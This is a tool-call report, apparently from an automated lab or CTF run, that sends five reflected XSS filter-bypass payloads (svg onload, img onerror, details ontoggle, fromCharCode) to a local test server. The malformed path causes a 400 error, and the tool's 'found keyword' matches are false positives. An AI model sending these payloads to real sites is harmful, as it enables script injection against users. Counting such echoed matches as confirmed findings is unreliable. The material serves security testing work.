# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Identifier**: xss_bypass_quote_filter_probe
- **Call ID**: 3ENy3J2DvIoZWFv9Q0AHPd6dtQt

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32809
concurrent: 5
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: \n/page?name=\"><svg/onload=alert(/XSS/)>\n/page?name=\"><svg/onload=alert(String.fromCharCode(88,83,83))>\n/page?name=\"><img/src=x onerror=alert(/XSS/)>\n/page?name=<svg/onload=alert(document.domain)>\n/page?name=\"><details/open/ontoggle=alert(/XSS/)>\n
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] \n/page?name=\"><svg/onload=alert(/XSS/)>\n/page?name=\"><svg/onload=alert(String.fromCharCode(88,83,83))>\n/page?name=\"><img/src=x onerror=alert(/XSS/)>\n/page?name=<svg/onload=alert(document.domain)>\n/page?name=\"><details/open/ontoggle=alert(/XSS/)>\n -> Status: 0, Size: 0 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Request #1: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Request #1: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3609320315.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/page?name=\"><svg/onload=alert(/XSS/)>\n/page?name=\"><svg/onload=alert(String.fromCharCode(88,83,83))>\n/page?name=\"><img/src=x onerror=alert(/XSS/)>\n/page?name=<svg/onload=alert(document.domain)>\n/page?name=\"><details/open/ontoggle=alert(/XSS/)>\n
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /%5Cn/page?name=\\"&gt;&lt;svg/onload=alert(/XSS/)&gt;\\n/page?name=\\"&gt;&lt;svg/onload=alert(String.fromCharCode(88,83,83))&gt;\\n/page?name=\\"&gt;&lt;img/src=x onerror=alert(/XSS/)&gt;\\n/page?name=&lt;svg/onload=alert(document.domain)&gt;\\n/page?name=\\"&gt;&lt;details/open/ontoggle=alert(/XSS/)&gt;\\n HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /%5Cn/page?name=\\"&gt;&lt;svg/onload=alert(/XSS/)&gt;\\n/page?name=\\"&gt;&lt;svg/onload=alert(String.fromCharCode(88,83,83))&gt;\\n/page?name=\\"&gt;&lt;img/src=x onerror=alert(/XSS/)&gt;\\n/page?name=&lt;svg/onload=alert(document.domain)&gt;\\n/page?name=\\"&gt;&lt;details/open/ontoggle=alert(/XSS/)&gt;\\n HTTP/1.1').
                                                                                          ^~~~                                                                                                                                                                                                                                                                                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /%5Cn/page?name=\\"&gt;&lt;svg/onload=alert(/XSS/)&gt;\\n/page?name=\\"&gt;&lt;svg/onload=alert(String.fromCharCode(88,83,83))&gt;\\n/page?name=\\"&gt;&lt;img/src=x onerror=alert(/XSS/)&gt;\\n/page?name=&lt;svg/onload=alert(document.domain)&gt;\\n/page?name=\\"&gt;&lt;details/open/ontoggle=alert(/XSS/)&gt;\\n HTTP/1.1').
                                                                                                                                                                                                                                 ^~~~                                                                                                                                          
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /%5Cn/page?name=\\"&gt;&lt;svg/onload=alert(/XSS/)&gt;\\n/page?name=\\"&gt;&lt;svg/onload=alert(String.fromCharCode(88,83,83))&gt;\\n/page?name=\\"&gt;&lt;img/src=x onerror=alert(/XSS/)&gt;\\n/page?name=&lt;svg/onload=alert(document.domain)&gt;\\n/page?name=\\"&gt;&lt;details/open/ontoggle=alert(/XSS/)&gt;\\n HTTP/1.1').
                                                                                                                                                                                                                                                                                                                                                       ^~~~                    
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/page?name=\"><svg/onload=alert(/XSS/)>\n/p...   0        0         
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
